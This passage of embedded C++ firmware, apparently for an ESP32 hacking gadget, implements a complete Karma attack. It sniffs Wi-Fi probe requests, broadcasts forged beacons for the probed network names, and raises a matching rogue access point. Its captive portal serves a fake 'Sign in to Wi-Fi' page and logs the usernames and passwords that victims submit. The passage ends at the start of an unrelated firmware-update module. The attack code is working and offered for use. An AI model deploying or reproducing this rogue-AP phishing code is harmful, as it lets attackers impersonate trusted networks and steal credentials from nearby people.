// Full-width row clear so AP / Top never ghost or overlay each other.
static bool paintInfoRow(int y, char* cache, size_t cacheSz, const char* text, uint16_t color,
                         int textMaxW) {
  if (!text) {
    text = "";
  }
  if (cache && strcmp(cache, text) == 0) {
    return false;
  }

  tft.setTextFont(1);
  tft.setTextSize(1);
  tft.fillRect(0, y, SCREEN_WIDTH, INFO_ROW_H, TFT_BLACK);
  tft.setTextColor(color, FEATURE_BG);
  tft.setCursor(CARD_MARGIN, y + 3);
  tft.print(text);
  (void)textMaxW;
  if (cache && cacheSz > 0) {
    strncpy(cache, text, cacheSz - 1);
    cache[cacheSz - 1] = '\0';
  }
  return true;
}

static void paintTextLine(int y, int x, int w, char* cache, size_t cacheSz, const char* text, uint16_t color) {
  (void)paintTextLineEx(y, x, w, cache, cacheSz, text, color);
}

static void updateNavLabels(bool force) {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (!force && s_navDrawn && s_navDrawnRunning == s_running) {
    return;
  }
  s_navDrawnRunning = s_running;
  s_navDrawn = true;
  setTouchNavLabels(s_running ? "Stop" : "Start", "Clear", "Exit", "Add", nullptr);
  redrawTouchButtonBar();
}

static bool parseSsidIe(const uint8_t* ie, int ieLen, char* out, size_t outSz) {
  if (!ie || ieLen < 2 || !out || outSz < 2) {
    return false;
  }
  int off = 0;
  while (off + 2 <= ieLen) {
    const uint8_t id = ie[off];
    const uint8_t len = ie[off + 1];
    if (off + 2 + len > ieLen) {
      break;
    }
    if (id == 0) {
      if (len == 0 || len > 32) {
        return false;
      }
      bool allZero = true;
      for (uint8_t i = 0; i < len; i++) {
        if (ie[off + 2 + i] != 0) {
          allZero = false;
          break;
        }
      }
      if (allZero) {
        return false;
      }
      const size_t n = min((size_t)len, outSz - 1);
      memcpy(out, &ie[off + 2], n);
      out[n] = '\0';
      return true;
    }
    off += 2 + len;
  }
  return false;
}

static void queueLogFromIsr(const char* text, uint16_t color) {
  strncpy(s_pendingLog, text, sizeof(s_pendingLog) - 1);
  s_pendingLog[sizeof(s_pendingLog) - 1] = '\0';
  s_pendingLogColor = color;
  s_logPending = true;
}

static int findSsidIndex(const char* ssid) {
  for (int i = 0; i < s_count; i++) {
    if (strcmp(s_list[i].ssid, ssid) == 0) {
      return i;
    }
  }
  return -1;
}

static int hottestIndex() {
  if (s_count <= 0) {
    return -1;
  }
  int best = 0;
  for (int i = 1; i < s_count; i++) {
    if (s_list[i].hits > s_list[best].hits) {
      best = i;
    } else if (s_list[i].hits == s_list[best].hits &&
               s_list[i].lastSeenMs > s_list[best].lastSeenMs) {
      best = i;
    }
  }
  return best;
}

static void recordProbeSsid(const char* ssid, int8_t rssi, uint8_t channel) {
  if (!ssid || !ssid[0]) {
    return;
  }

  bool isNew = false;
  portENTER_CRITICAL(&s_mux);
  int found = findSsidIndex(ssid);
  if (found >= 0) {
    if (s_list[found].hits < 0xFFFF) {
      s_list[found].hits++;
    }
    s_list[found].rssi = rssi;
    s_list[found].lastSeenMs = millis();
    if (channel >= 1 && channel <= 14) {
      s_list[found].channel = channel;
    }
  } else if (s_count < MAX_PROBE_SSIDS) {
    ProbeSsid& e = s_list[s_count];
    strncpy(e.ssid, ssid, sizeof(e.ssid) - 1);
    e.ssid[sizeof(e.ssid) - 1] = '\0';
    e.hits = 1;
    e.rssi = rssi;
    e.channel = (channel >= 1 && channel <= 14) ? channel : s_channel;
    e.lastSeenMs = millis();
    s_count++;
    isNew = true;
  }
  portEXIT_CRITICAL(&s_mux);

  if (isNew) {
    char buf[48];
    snprintf(buf, sizeof(buf), "[+] learn %s", ssid);
    queueLogFromIsr(buf, GREEN);
    s_headerDirty = true;
  }
}

static void snifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!feature_active || !s_running) {
    return;
  }
  if (type != WIFI_PKT_MGMT && type != WIFI_PKT_MISC) {
    return;
  }

  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  if (!pkt || !pkt->payload) {
    return;
  }

  const uint8_t* p = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) {
    return;
  }
  if ((p[0] & 0xFC) != 0x40) {
    return;
  }

  s_probeFrames++;

  char ssid[33];
  bool ok = parseSsidIe(p + 24, len - 24, ssid, sizeof(ssid));
  if (!ok && len > 28) {
    ok = parseSsidIe(p + 24, len - 28, ssid, sizeof(ssid));
  }
  if (!ok) {
    return;
  }
  for (const char* c = ssid; *c; ++c) {
    if ((uint8_t)*c < 0x20 || (uint8_t)*c > 0x7E) {
      return;
    }
  }

  s_namedProbes++;
  uint8_t ch = pkt->rx_ctrl.channel;
  if (ch < 1 || ch > 14) {
    ch = s_channel;
  }
  recordProbeSsid(ssid, pkt->rx_ctrl.rssi, ch);
}

static uint16_t buildBeacon(const char* ssid, uint8_t channel, uint8_t* out, uint16_t outMax) {
  if (!ssid || !out || outMax < 64) {
    return 0;
  }
  const uint8_t ssidLen = (uint8_t)min((size_t)32, strlen(ssid));
  // 24 hdr + 12 fixed + 2+ssid + 10 rates + 3 ds
  const uint16_t need = (uint16_t)(24 + 12 + 2 + ssidLen + 10 + 3);
  if (need > outMax) {
    return 0;
  }

  uint16_t pos = 0;
  out[pos++] = 0x80;  // Beacon
  out[pos++] = 0x00;
  out[pos++] = 0x00;
  out[pos++] = 0x00;
  memset(&out[pos], 0xFF, 6);  // DA broadcast
  pos += 6;
  memcpy(&out[pos], s_srcMac, 6);  // SA
  pos += 6;
  memcpy(&out[pos], s_srcMac, 6);  // BSSID
  pos += 6;
  out[pos++] = 0x00;
  out[pos++] = 0x00;  // seq

  memset(&out[pos], 0, 8);  // timestamp
  pos += 8;
  out[pos++] = 0x64;
  out[pos++] = 0x00;  // beacon interval
  out[pos++] = 0x01;
  out[pos++] = 0x04;  // caps: ESS + privacy off / short preamble-ish

  out[pos++] = 0x00;
  out[pos++] = ssidLen;
  memcpy(&out[pos], ssid, ssidLen);
  pos += ssidLen;

  static const uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c};
  memcpy(&out[pos], rates, sizeof(rates));
  pos += sizeof(rates);

  out[pos++] = 0x03;
  out[pos++] = 0x01;
  out[pos++] = channel;
  return pos;
}

static void sendNextBeacon() {
  if (!s_running || s_count <= 0) {
    return;
  }
  if (millis() - s_lastBeaconMs < BEACON_GAP_MS) {
    return;
  }
  s_lastBeaconMs = millis();

  if (s_beaconIdx >= s_count) {
    s_beaconIdx = 0;
  }

  ProbeSsid entry;
  portENTER_CRITICAL(&s_mux);
  entry = s_list[s_beaconIdx];
  const int n = s_count;
  portEXIT_CRITICAL(&s_mux);

  s_beaconIdx = (uint8_t)((s_beaconIdx + 1) % max(1, n));

  // Randomize locally-administered MAC each burst for variety.
  s_srcMac[1] = random(256);
  s_srcMac[2] = random(256);
  s_srcMac[3] = random(256);
  s_srcMac[4] = random(256);
  s_srcMac[5] = random(256);
  s_srcMac[0] = 0x02;

  const uint16_t len = buildBeacon(entry.ssid, s_channel, s_beaconFrame, sizeof(s_beaconFrame));
  if (len == 0) {
    return;
  }
  esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
  if (esp_wifi_80211_tx(WIFI_IF_AP, s_beaconFrame, len, false) == ESP_OK) {
    s_beaconsSent++;
  }
}

static void stopPortal() {
  s_server.stop();
  s_dns.stop();
  s_portalUp = false;
}

static void karmaRedirectLogin() {
  s_server.sendHeader("Location", "/login.html", true);
  s_server.send(302, "text/plain", "");
}

static void karmaHandleLoginPost() {
  String user = s_server.hasArg("username") ? s_server.arg("username") : "";
  String pass = s_server.hasArg("password") ? s_server.arg("password") : "";
  user.trim();
  pass.trim();
  if (user.length() > 0 || pass.length() > 0) {
    strncpy(s_lastUser, user.c_str(), sizeof(s_lastUser) - 1);
    s_lastUser[sizeof(s_lastUser) - 1] = '\0';
    strncpy(s_lastPass, pass.c_str(), sizeof(s_lastPass) - 1);
    s_lastPass[sizeof(s_lastPass) - 1] = '\0';
    s_credCount++;
    char buf[48];
    snprintf(buf, sizeof(buf), "[!] cred %s / %s", s_lastUser, s_lastPass);
    logLine(buf, ORANGE);
  }
  s_server.send(200, "text/html",
                "<html><body style='font-family:sans-serif;text-align:center;padding:40px'>"
                "<h3>Connecting...</h3></body></html>");
}

static const char* kLoginHtml =
    "<!DOCTYPE html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'>"
    "<title>Wi-Fi Login</title><style>"
    "body{font-family:Arial,sans-serif;text-align:center;padding:24px;background:#f2f2f2}"
    ".box{max-width:360px;margin:auto;padding:20px;background:#fff;border-radius:10px}"
    "input{width:100%;padding:10px;margin:8px 0;box-sizing:border-box}"
    "button{width:100%;padding:12px;background:#007BFF;color:#fff;border:0;border-radius:6px}"
    "</style></head><body><div class='box'><h2>Sign in to Wi-Fi</h2>"
    "<form method='POST' action='/login'>"
    "<input name='username' placeholder='Username' required>"
    "<input name='password' type='password' placeholder='Password' required>"
    "<button type='submit'>Connect</button></form></div></body></html>";

static bool s_karmaHandlersRegistered = false; // Mark 1.31 register once
static void ensurePortal() {
  if (s_portalUp) {
    return;
  }
  s_dns.setErrorReplyCode(DNSReplyCode::NoError);
  s_dns.start(DNS_PORT, "*", WiFi.softAPIP());
  if (!s_karmaHandlersRegistered) {
  s_karmaHandlersRegistered = true;
  s_server.on("/generate_204", HTTP_GET, karmaRedirectLogin);
  s_server.on("/hotspot-detect.html", HTTP_GET, karmaRedirectLogin);
  s_server.on("/ncsi.txt", HTTP_GET, karmaRedirectLogin);
  s_server.on("/connecttest.txt", HTTP_GET, karmaRedirectLogin);
  s_server.on("/login.html", HTTP_GET, []() { s_server.send(200, "text/html", kLoginHtml); });
  s_server.on("/", HTTP_GET, karmaRedirectLogin);
  s_server.on("/login", HTTP_POST, karmaHandleLoginPost);
  s_server.onNotFound(karmaRedirectLogin);
  }
  s_server.begin();
  s_portalUp = true;
  logLine("[*] Portal ready", UI_DIM_TEXT);
}

static void applySoftAp(const char* ssid, uint8_t channel) {
  if (!ssid || !ssid[0]) {
    return;
  }
  if (channel < 1 || channel > 14) {
    channel = 6;
  }
  s_channel = channel;
  strncpy(s_apSsid, ssid, sizeof(s_apSsid) - 1);
  s_apSsid[sizeof(s_apSsid) - 1] = '\0';

  WiFi.softAPdisconnect(true);
  delay(30);
  // Mark 1.33 checked (audit 12): on failure clear SSID so
  // maybeSwitchAp retries instead of beaconing a dead AP name.
  if (!wifiModeChecked(WIFI_AP, "KarmaAttack") ||
      !wifiSoftApChecked(s_apSsid, nullptr, s_channel, 0, 4, "KarmaAttack")) {
    soundPlay(SoundFx::Error);
    logLine("[!] AP start failed", UI_WARN);
    s_apSsid[0] = '\0';
    s_headerDirty = true;
    return;
  }
  delay(40);
  esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);

  // Keep sniffing while AP is up.
  wifi_promiscuous_filter_t filt = {};
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_promiscuous_rx_cb(snifferCallback);
  esp_wifi_set_promiscuous(true);

  ensurePortal();
  s_headerDirty = true;

  char buf[48];
  snprintf(buf, sizeof(buf), "[*] AP -> %s", s_apSsid);
  logLine(buf, ORANGE);
}

static void maybeSwitchAp() {
  if (!s_running || s_count <= 0) {
    return;
  }
  if (millis() - s_lastApSwitchMs < AP_SWITCH_MS) {
    return;
  }

  const int best = hottestIndex();
  if (best < 0) {
    return;
  }

  ProbeSsid e;
  portENTER_CRITICAL(&s_mux);
  e = s_list[best];
  portEXIT_CRITICAL(&s_mux);

  if (best == s_activeApIndex && strcmp(s_apSsid, e.ssid) == 0) {
    s_lastApSwitchMs = millis();
    return;
  }

  s_activeApIndex = best;
  s_lastApSwitchMs = millis();
  applySoftAp(e.ssid, e.channel);
}

static void hopIfNeeded() {
  // Only hop while running with no learned SSIDs yet (learning phase).
  if (!s_running || s_count > 0) {
    return;
  }
  if (millis() - s_lastHopMs < HOP_MS) {
    return;
  }
  s_lastHopMs = millis();
  s_channel++;
  if (s_channel > 13) {
    s_channel = 1;
  }
  esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
  // Channel is not shown in the header — avoid dirtying UI on every hop.
}

static void scrollTerm() {
  const int cap = termVisibleLines();
  for (int i = 0; i < cap - 1; i++) {
    s_term[i] = s_term[i + 1];
    s_termColor[i] = s_termColor[i + 1];
  }
}

static void paintTermLine(int index) {
  const int cap = termVisibleLines();
  if (index < 0 || index >= s_termLines || index >= cap) {
    return;
  }
  const int y = TERM_TOP_Y + index * LINE_HEIGHT;
  if (y + LINE_HEIGHT > wifiContentBottom()) {
    return;
  }
  tft.fillRect(CARD_MARGIN, y, SCREEN_WIDTH - CARD_MARGIN * 2, LINE_HEIGHT, TFT_BLACK);
  tft.setTextColor(s_termColor[index], FEATURE_BG);
  tft.setCursor(CARD_MARGIN, y);
  tft.print(s_term[index]);
}

static void redrawTerm() {
  const int cap = termVisibleLines();
  const int bodyBottom = wifiContentBottom();
  // Clear log zone once, then paint lines (avoids per-line gap flicker).
  const int h = bodyBottom - TERM_TOP_Y;
  if (h > 0) {
    tft.fillRect(0, TERM_TOP_Y, SCREEN_WIDTH, h, TFT_BLACK);
  }
  for (int i = 0; i < s_termLines && i < cap; i++) {
    const int y = TERM_TOP_Y + i * LINE_HEIGHT;
    if (y + LINE_HEIGHT > bodyBottom) {
      break;
    }
    tft.setTextColor(s_termColor[i], FEATURE_BG);
    tft.setCursor(CARD_MARGIN, y);
    tft.print(s_term[i]);
  }
}

static void logLine(const String& text, uint16_t color) {
  if (!feature_active) {
    return;
  }
  const int cap = termVisibleLines();
  bool scrolled = false;
  if (s_termLines >= cap) {
    scrollTerm();
    s_termLines = cap - 1;
    scrolled = true;
  }
  s_term[s_termLines] = text;
  s_termColor[s_termLines] = color;
  s_termLines++;
  if (scrolled) {
    redrawTerm();
  } else {
    paintTermLine(s_termLines - 1);
  }
}

static void flushPendingLog() {
  if (!s_logPending) {
    return;
  }
  s_logPending = false;
  logLine(String(s_pendingLog), s_pendingLogColor);
}

static void updateHeader(bool force) {
  if (force) {
    invalidateHeaderCache();
  }
  tickBeaconRate();

  // Draw static chrome once. Never wipe this region on later force refreshes.
  if (!s_chromeDrawn) {
    tft.fillRect(0, CARDS_Y, SCREEN_WIDTH, TERM_TOP_Y - CARDS_Y, TFT_BLACK);
    drawStatCardsChrome();
    tft.setTextColor(UI_DIM_TEXT, FEATURE_BG);
    tft.setCursor(CARD_MARGIN, ACT_LABEL_Y);
    tft.print("ACTIVITY");
    tft.drawFastHLine(68, ACT_LABEL_Y + 4, SCREEN_WIDTH - CARD_MARGIN - 68, UI_LINE);
    s_chromeDrawn = true;
  }

  char v0[10];
  char v1[10];
  char v2[10];
  const uint8_t clients = (uint8_t)WiFi.softAPgetStationNum();
  snprintf(v0, sizeof(v0), "%d", s_count);
  snprintf(v1, sizeof(v1), "%u", (unsigned)(s_running ? s_beaconRate : 0));
  snprintf(v2, sizeof(v2), "%u", (unsigned)clients);
  paintStatCardValue(0, v0, s_count > 0 ? WHITE : UI_DIM_TEXT);
  paintStatCardValue(1, v1, (s_running && s_beaconRate > 0) ? ORANGE : UI_DIM_TEXT);
  paintStatCardValue(2, v2, clients > 0 ? GREEN : UI_DIM_TEXT);

  // Keep AP/status text stable — no live probe counters (those caused flicker).
  char apLine[52];
  uint16_t apColor = UI_DIM_TEXT;
  if (s_apSsid[0] && s_running) {
    const bool placeholder = (strcmp(s_apSsid, "Karma") == 0 && s_count == 0);
    if (placeholder) {
      snprintf(apLine, sizeof(apLine), "Waiting for probes...");
      apColor = UI_DIM_TEXT;
    } else {
      char ssidShort[22];
      truncSsid(ssidShort, sizeof(ssidShort), s_apSsid, 18);
      snprintf(apLine, sizeof(apLine), "AP: %s", ssidShort);
      apColor = FEATURE_TEXT;
    }
  } else if (s_running) {
    snprintf(apLine, sizeof(apLine), "Listening for probes...");
    apColor = UI_TEXT;
  } else if (s_count > 0) {
    snprintf(apLine, sizeof(apLine), "Ready - press Start");
    apColor = UI_TEXT;
  } else {
    snprintf(apLine, sizeof(apLine), "No SSIDs - Start or Add");
    apColor = UI_DIM_TEXT;
  }
  paintInfoRow(AP_Y, s_hdrCacheAp, sizeof(s_hdrCacheAp), apLine, apColor,
               SCREEN_WIDTH - CARD_MARGIN * 2);

  char topLine[52];
  uint16_t topColor = UI_DIM_TEXT;
  int wantBars = -1;
  ProbeSsid best;
  if (bestSsidSnapshot(best)) {
    char ssidShort[20];
    truncSsid(ssidShort, sizeof(ssidShort), best.ssid, 16);
    snprintf(topLine, sizeof(topLine), "Top: %s", ssidShort);
    topColor = s_running ? ORANGE : UI_TEXT;
    wantBars = rssiBars(best.rssi);
  } else if (s_running) {
    snprintf(topLine, sizeof(topLine), "Top: waiting...");
  } else {
    snprintf(topLine, sizeof(topLine), "Add = seed a test SSID");
  }

  // Full-row clear keeps AP / Top from stacking when text changes.
  const bool topChanged = paintInfoRow(TOP_Y, s_hdrCacheTop, sizeof(s_hdrCacheTop),
                                       topLine, topColor,
                                       SCREEN_WIDTH - CARD_MARGIN - BAR_ZONE_W);
  if (force || topChanged) {
    s_barsCache = -2;
  }
  if (wantBars != s_barsCache) {
    const int barX = SCREEN_WIDTH - BAR_ZONE_W + 2;
    // Row already cleared when text changed; only clear bar zone on bar-only updates.
    if (!topChanged) {
      tft.fillRect(barX, TOP_Y, BAR_ZONE_W - 2, INFO_ROW_H, TFT_BLACK);
    }
    if (wantBars >= 0) {
      drawSignalBars(barX, TOP_Y + 12, wantBars);
    }
    s_barsCache = wantBars;
  }

  s_headerDirty = false;
}

static void drawDashboard(bool full) {
  tft.drawFastHLine(0, 19, 240, UI_LINE);
  if (full) {
    wifiClearBody(TFT_BLACK);
    invalidateHeaderCache();
    s_chromeDrawn = false;
  }
  updateHeader(true);
  if (full) {
    redrawTerm();
  }
  updateNavLabels(true);
}

static void resetBeaconStats() {
  s_beaconsSent = 0;
  s_beaconRate = 0;
  s_beaconsAtMark = 0;
  s_rateMarkMs = millis();
}

static void clearLearned() {
  portENTER_CRITICAL(&s_mux);
  s_count = 0;
  portEXIT_CRITICAL(&s_mux);
  s_beaconIdx = 0;
  s_activeApIndex = -1;
  resetBeaconStats();
  s_probeFrames = 0;
  s_namedProbes = 0;
  s_apSsid[0] = '\0';
  logLine("[*] Cleared learned SSIDs", UI_WARN);
  s_headerDirty = true;
  updateHeader(true);
}

static void stopKarma() {
  const bool wasRunning = s_running;
  s_running = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  // Mark 1.33 (audit 18): Karma sniffed MGMT-only; restore
  // MGMT|CTRL|DATA|MISC or PacketMonitor/DeauthDetect after Karma
  // see only MGMT and the graph stays flat.
  wifiPromiscuousFilterRestoreAll();
  if (wasRunning && !s_karmaSuppressDraw) {
    soundPlay(SoundFx::ToggleOff);
  }
  stopPortal();
  WiFi.softAPdisconnect(true);
  s_activeApIndex = -1;
  s_apSsid[0] = '\0';
  s_headerDirty = true;
  if (!s_karmaSuppressDraw) { // Mark 1.31 exit() must be draw-free
    if (wasRunning) {
      logLine("[*] Stopped", UI_WARN);
    }
    updateHeader(true);
    updateNavLabels(true);
  }
}

static void startKarma() {
  if (s_running) {
    stopKarma();
  } else {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    stopPortal();
    WiFi.softAPdisconnect(true);
  }

  // Placeholder AP until a probed SSID is learned.
  // Mark 1.33 checked (audit 12): refuse Start on a dead radio.
  if (!wifiModeChecked(WIFI_AP, "KarmaAttack") ||
      !wifiSoftApChecked("Karma", nullptr, s_channel, 0, 4, "KarmaAttack")) {
    s_running = false;
    updateHeader(true);
    updateNavLabels(true);
    wifiShowRadioError("Karma", "AP start failed"); // reaudit 25 last
    return;
  }
  delay(40);
  strncpy(s_apSsid, "Karma", sizeof(s_apSsid) - 1);
  s_apSsid[sizeof(s_apSsid) - 1] = '\0';

  wifi_promiscuous_filter_t filt = {};
  filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&filt);
  esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous_rx_cb(snifferCallback);
  esp_wifi_set_promiscuous(true);

  ensurePortal();

  s_running = true;
  s_lastHopMs = millis();
  s_lastApSwitchMs = 0;
  s_lastBeaconMs = 0;
  resetBeaconStats();
  s_headerDirty = true;

  soundPlay(SoundFx::ToggleOn);
  logLine("[+] LIVE - answering probes", GREEN);
  if (s_count > 0) {
    maybeSwitchAp();
  } else {
    logLine("[*] Waiting for probes...", UI_DIM_TEXT);
  }
  updateHeader(true);
  updateNavLabels(true);
}

static void promptAddSsid() {
  const bool wasRunning = s_running;
  if (wasRunning) {
    // Keep radio up but pause UI takeover.
  }

  OnScreenKeyboardConfig cfg;
  cfg.titleLine1 = "[!] Seed SSID for Karma";
  cfg.titleLine2 = "Learned list + beacons (Shuffle ok)";
  osKeyboardUseStandardLayout(cfg);
  cfg.maxLen = 31;
  cfg.shuffleNames = kTestSsids;
  cfg.shuffleCount = kTestSsidCount;
  cfg.buttonsY = 195;
  cfg.backLabel = "Back";
  cfg.middleLabel = "Shuffle";
  cfg.okLabel = "OK";
  cfg.enableShuffle = true;
  cfg.requireNonEmpty = true;
  cfg.emptyErrorMsg = "SSID cannot be empty!";

  OnScreenKeyboardResult r = showOnScreenKeyboard(cfg, "TestKarma");
  s_uiDrawn = false;

  float v = readBatteryVoltage();
  drawStatusBar(v, true);
  redrawTouchButtonBar();
  runUI();
  drawDashboard(true);

  if (r.accepted && r.text.length() > 0) {
    recordProbeSsid(r.text.c_str(), -40, s_channel);
    flushPendingLog();
    char buf[48];
    snprintf(buf, sizeof(buf), "[+] seeded %s", r.text.c_str());
    logLine(buf, GREEN);
    if (wasRunning || s_running) {
      s_lastApSwitchMs = 0;
      maybeSwitchAp();
    } else {
      logLine("[*] Press Start to beacon/answer", UI_TEXT);
    }
    s_headerDirty = true;
    updateHeader();
  } else {
    logLine("[*] Add cancelled", UI_DIM_TEXT);
  }
  updateNavLabels();
}

static void handleNavButtons() {
  const unsigned long now = millis();
  if (now - s_lastBtnMs < BTN_DEBOUNCE_MS) {
    (void)isButtonPressedEdge(BTN_LEFT);
    (void)isButtonPressedEdge(BTN_RIGHT);
    (void)isButtonPressedEdge(BTN_UP);
    (void)isButtonPressedEdge(BTN_DOWN);
    return;
  }

  if (isButtonPressedEdge(BTN_LEFT)) {
    if (s_running) {
      stopKarma();
    } else {
      startKarma();
    }
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_DOWN)) {
    clearLearned();
    s_lastBtnMs = now;
    return;
  }
  if (isButtonPressedEdge(BTN_UP)) {
    promptAddSsid();
    s_lastBtnMs = now;
    return;
  }
}

static void runUI() {
  static int iconX[ICON_NUM] = {220, 10};
  static int iconY = STATUS_BAR_Y_OFFSET;
  static const unsigned char* icons[ICON_NUM] = {
      bitmap_icon_undo,
      bitmap_icon_go_back};

  if (!s_uiDrawn) {
    tft.fillRect(0, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH, STATUS_BAR_HEIGHT, DARK_GRAY);
    for (int i = 0; i < ICON_NUM; i++) {
      if (icons[i] != NULL) {
        tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_WHITE);
      }
    }
    tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
    s_uiDrawn = true;
  }

  static unsigned long lastAnimationTime = 0;
  static int animationState = 0;
  static int activeIcon = -1;

  switch (animationState) {
    case 0:
      break;
    case 1:
      if (millis() - lastAnimationTime >= 150) {
        tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, TFT_WHITE);
        animationState = 2;
        lastAnimationTime = millis();
      }
      break;
    case 2:
      if (millis() - lastAnimationTime >= 200) {
        animationState = 3;
        lastAnimationTime = millis();
      }
      break;
    case 3:
      if (activeIcon == 0) {
        clearLearned();
      }
      animationState = 0;
      activeIcon = -1;
      break;
  }

  static unsigned long lastTouchCheck = 0;
  if (millis() - lastTouchCheck >= 50) {
    int x, y;
    if (feature_active && readTouchXY(x, y)) {
      if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
        for (int i = 0; i < ICON_NUM; i++) {
          if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
            if (icons[i] != NULL && animationState == 0) {
              if (i == 1) {
                feature_exit_requested = true;
              } else {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                animationState = 1;
                activeIcon = i;
                lastAnimationTime = millis();
              }
            }
            break;
          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

static void teardown() {
  stopKarma();
  wifiRadioResetForMenu(); // Mark 1.31 central reset (was OFF->STA dance)
}

void exit() { // Mark 1.31
  s_karmaSuppressDraw = true;
  teardown();
  s_karmaSuppressDraw = false;
  wifiFeatureLog("KarmaAttack", "exit");
}

void karmaSetup() {
  if (!wifiHeapGuardOk("KarmaAttack")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  featureClearContent(FEATURE_BG);

  setupTouchscreen();
  s_uiDrawn = false;
  s_running = false;
  s_count = 0;
  s_termLines = 0;
  s_probeFrames = 0;
  s_namedProbes = 0;
  s_credCount = 0;
  s_lastUser[0] = '\0';
  s_lastPass[0] = '\0';
  s_apSsid[0] = '\0';
  s_activeApIndex = -1;
  s_channel = 6;
  s_logPending = false;
  s_headerDirty = true;
  s_lastClients = 0;
  s_navDrawn = false;
  s_chromeDrawn = false;
  resetBeaconStats();
  invalidateHeaderCache();

  float v = readBatteryVoltage();
  drawStatusBar(v, true);
  redrawTouchButtonBar();
  runUI();

  drawDashboard(true);
  logLine("[*] Answers probe SSIDs", UI_TEXT);
  logLine("[*] Start, or Add to seed", UI_DIM_TEXT);
}

void karmaLoop() {
  if (feature_exit_requested) {
    teardown();
    return;
  }
  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    teardown();
    feature_exit_requested = true;
    return;
  }

  handleNavButtons();
  flushPendingLog();
  hopIfNeeded();
  updateStatusBar();
  runUI();
  maintainTouchNavBar();

  if (feature_exit_requested) {
    teardown();
    return;
  }

  if (s_running) {
    maybeSwitchAp();
    sendNextBeacon();
    if (s_portalUp) {
      s_dns.processNextRequest();
      s_server.handleClient();
    }

    const uint8_t clients = (uint8_t)WiFi.softAPgetStationNum();
    if (clients != s_lastClients) {
      if (clients > s_lastClients) {
        logLine("[!] Client joined", ORANGE);
      } else {
        logLine("[*] Client left", UI_DIM_TEXT);
      }
      s_lastClients = clients;
      s_headerDirty = true;
    }
  }

  const uint32_t now = millis();
  if (s_headerDirty || now - s_lastStatsMs > STATS_MS) {
    updateHeader(false);
    s_lastStatsMs = now;
  }
  delay(5); // Mark 1.33 idle yield (audit 32); beacon gap is 15 ms
}

}  // namespace KarmaAttack


namespace FirmwareUpdate {

#define FIRMWARE_FILE "/firmware.bin"

#define SCREEN_WIDTH 240
#define SCREEN_HEIGHT 320

#define BUTTON_WIDTH 230
#define BUTTON_HEIGHT 20
#define BUTTON1_X 5
#define BUTTON1_Y 50
#define BUTTON2_X 5
#define BUTTON2_Y 80

#define TAB_BUTTON_WIDTH 57
#define TAB_BUTTON_HEIGHT 16
#define TAB_LEFT_X 0
#define TAB_MIDDLE_X 117
#define TAB_RIGHT_X 177
#define TAB_Y 304

#define TS_MIN_X 300
#define TS_MAX_X 3800
#define TS_MIN_Y 300
#define TS_MAX_Y 3800

#define FW_NETWORKS_PER_PAGE 5
#define NETWORK_Y_START 64
#define NETWORK_ROW_HEIGHT 38

#define PASSWORD_MAX_LENGTH 63

char selectedSSID[33] = "";
char wifiPassword[PASSWORD_MAX_LENGTH + 1] = "";
static uint8_t s_selectedAuth = WIFI_AUTH_WPA2_PSK; // reaudit 9 open-AP join

typedef struct {
  char ssid[32];
  int8_t rssi;
  uint8_t channel;
  uint8_t authmode;
} NetworkInfo;

void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled);
void drawTabBar(const char* leftButton, bool leftDisabled, const char* prevButton, bool prevDisabled, const char* nextButton, bool nextDisabled);
void drawMenu();
bool checkButton(int16_t x, int16_t y, int buttonX, int buttonY, int buttonW, int buttonH);
static bool waitForTouchXY(int& x, int& y);
void performSDUpdate();
void drawNetworkList(int, int, NetworkInfo*, int);
bool selectWiFiNetwork();
bool enterWiFiPassword();
void performGitHubOTAUpdate(); // Mark 1.30

static bool uiDrawn = false;
static FeatureUI::Button s_fwFooter[4];
static uint8_t s_fwFooterCount = 0;
static char s_fwNavCache[5][16] = {{0}};

static void fwResetNavCache() {
  for (int i = 0; i < 5; ++i) {
    s_fwNavCache[i][0] = '\0';
  }
}

static int fwContentBottom() {
  return featureHasTouchNavBar() ? (int)touchNavContentBottomY() : SCREEN_HEIGHT;
}

static void fwUpdateNavLabels(const char* left, const char* down, const char* center,
                              const char* up, const char* right) {
  if (!featureHasTouchNavBar()) {
    return;
  }
  const char* src[5] = {left, down, center, up, right};
  bool same = true;
  for (int i = 0; i < 5; ++i) {
    const char* s = (src[i] && src[i][0]) ? src[i] : "";
    if (strcmp(s_fwNavCache[i], s) != 0) {
      same = false;
      break;
    }
  }
  if (same) {
    return;
  }
  for (int i = 0; i < 5; ++i) {
